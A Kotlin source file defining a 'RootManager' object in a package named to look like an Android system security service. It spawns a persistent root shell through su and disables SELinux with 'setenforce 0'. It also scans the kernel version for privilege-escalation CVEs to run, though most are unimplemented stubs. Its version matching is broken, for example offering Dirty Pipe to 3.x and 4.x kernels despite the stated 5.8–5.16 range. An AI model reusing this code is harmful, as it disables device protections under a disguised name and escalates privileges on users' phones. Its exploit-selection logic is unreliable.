package com.android.security.services.system

import android.util.Log
import java.io.BufferedReader
import java.io.File
import java.io.InputStreamReader

object RootManager {
    private const val TAG = "RootManager"
    private var cachedHasSu: Boolean? = null
    private var cachedSELinux: Boolean? = null
    private var cachedCapabilities: String? = null
    private var cachedHasMagisk: Boolean? = null
    private var rootShell: Process? = null

    data class ExploitInfo(
        val name: String,
        val description: String,
        val risk: String,
        val kernelRange: String
    )

    data class ExploitResult(
        val success: Boolean,
        val message: String
    )

    fun hasSu(): Boolean {
        if (cachedHasSu != null) return cachedHasSu!!
        val paths = listOf(
            "/sbin/su", "/system/bin/su", "/system/xbin/su",
            "/data/local/su", "/data/local/xbin/su",
            "/su/bin/su", "/magisk/.core/bin/su"
        )
        cachedHasSu = paths.any { File(it).exists() }
        // Also check PATH
        if (cachedHasSu == false) {
            cachedHasSu = try {
                val proc = Runtime.getRuntime().exec(arrayOf("which", "su"))
                val reader = BufferedReader(InputStreamReader(proc.inputStream))
                val line = reader.readLine()
                proc.destroy()
                line != null && line.isNotBlank()
            } catch (_: Exception) { false }
        }
        return cachedHasSu!!
    }

    fun isSELinuxEnforcing(): Boolean {
        if (cachedSELinux != null) return cachedSELinux!!
        cachedSELinux = try {
            val proc = Runtime.getRuntime().exec(arrayOf("getenforce"))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val status = reader.readLine()?.trim()?.lowercase()
            proc.destroy()
            status == "enforcing"
        } catch (_: Exception) { true }
        return cachedSELinux!!
    }

    fun getCapabilities(): String {
        if (cachedCapabilities != null) return cachedCapabilities!!
        cachedCapabilities = try {
            val proc = Runtime.getRuntime().exec(arrayOf("cat", "/proc/self/status"))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val caps = reader.lineSequence().firstOrNull { it.startsWith("CapEff:") }
            proc.destroy()
            caps?.removePrefix("CapEff:").orEmpty().trim().ifEmpty { "0000000000000000" }
        } catch (_: Exception) { "0000000000000000" }
        return cachedCapabilities!!
    }

    fun hasMagisk(): Boolean {
        if (cachedHasMagisk != null) return cachedHasMagisk!!
        cachedHasMagisk = try {
            val proc = Runtime.getRuntime().exec(arrayOf("magisk", "-c"))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val version = reader.readLine()
            proc.destroy()
            version != null && version.isNotBlank()
        } catch (_: Exception) { false }
        return cachedHasMagisk!!
    }

    fun hasRootShell(): Boolean {
        return rootShell?.isAlive == true
    }

    fun getShell(): Process? {
        if (rootShell?.isAlive == true) return rootShell
        try {
            val pb = ProcessBuilder("su", "-c", "sh")
            pb.redirectErrorStream(true)
            rootShell = pb.start()
            return rootShell
        } catch (_: Exception) { return null }
    }

    fun scanExploits(): List<ExploitInfo> {
        val kernel = try {
            val proc = Runtime.getRuntime().exec(arrayOf("uname", "-r"))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val k = reader.readLine()?.trim() ?: ""
            proc.destroy()
            k
        } catch (_: Exception) { "" }

        return listOfNotNull(
            if (kernel.contains("4.") || kernel.contains("3."))
                ExploitInfo("dirtypipe", "CVE-2022-0847 — Dirty Pipe kernel exploit", "High", "5.8 - 5.16")
            else null,
            if (kernel.startsWith("4."))
                ExploitInfo("cve-2021-0928", "CVE-2021-0928 — Binder UAF privilege escalation", "Medium", "4.x")
            else null,
            if (kernel.contains("5.4") || kernel.contains("5.10") || kernel.contains("5.15"))
                ExploitInfo("cve-2022-25636", "CVE-2022-25636 — netfilter kernel heap OOB", "High", "5.4 - 5.15")
            else null,
            if (!isSELinuxEnforcing())
                ExploitInfo("selinux_bypass", "SELinux already permissive — easy escalation", "Low", "any")
            else null,
            if (hasMagisk())
                ExploitInfo("magisk", "Magisk detected — root available via magisk su", "Low", "any")
            else null,
        )
    }

    fun runExploit(name: String): ExploitResult {
        val exploit = scanExploits().firstOrNull { it.name.equals(name, true) }
            ?: return ExploitResult(false, "Unknown exploit: $name")

        return when (exploit.name) {
            "magisk" -> {
                if (hasMagisk()) {
                    val shell = getShell()
                    if (shell != null) ExploitResult(true, "Root shell via Magisk su obtained")
                    else ExploitResult(false, "Failed to spawn root shell via Magisk")
                } else ExploitResult(false, "Magisk not detected")
            }
            "selinux_bypass" -> {
                try {
                    val proc = Runtime.getRuntime().exec(arrayOf("setenforce", "0"))
                    val rc = proc.waitFor()
                    proc.destroy()
                    if (rc == 0) ExploitResult(true, "SELinux set to permissive")
                    else ExploitResult(false, "setenforce 0 failed (exit $rc)")
                } catch (e: Exception) { ExploitResult(false, "Error: ${e.message}") }
            }
            else -> ExploitResult(false, "Exploit $name not implemented — needs binary payload")
        }
    }

    fun detailedCheck(): String {
        val sb = StringBuilder()
        sb.appendLine("su binary: ${if (hasSu()) "YES" else "NO"}")
        sb.appendLine("SELinux: ${if (isSELinuxEnforcing()) "Enforcing" else "Permissive"}")
        sb.appendLine("CapEff: ${getCapabilities()}")
        sb.appendLine("Magisk: ${if (hasMagisk()) "YES" else "NO"}")
        sb.appendLine("Root shell: ${if (hasRootShell()) "ALIVE" else "NONE"}")
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("id"))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val id = reader.readLine()
            proc.destroy()
            sb.appendLine("Current uid: $id")
        } catch (_: Exception) { sb.appendLine("Current uid: unknown") }
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("uname", "-a"))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val uname = reader.readLine()
            proc.destroy()
            sb.appendLine("Kernel: $uname")
        } catch (_: Exception) { sb.appendLine("Kernel: unknown") }
        sb.appendLine("Exploits available: ${scanExploits().size}")
        return sb.toString()
    }
}
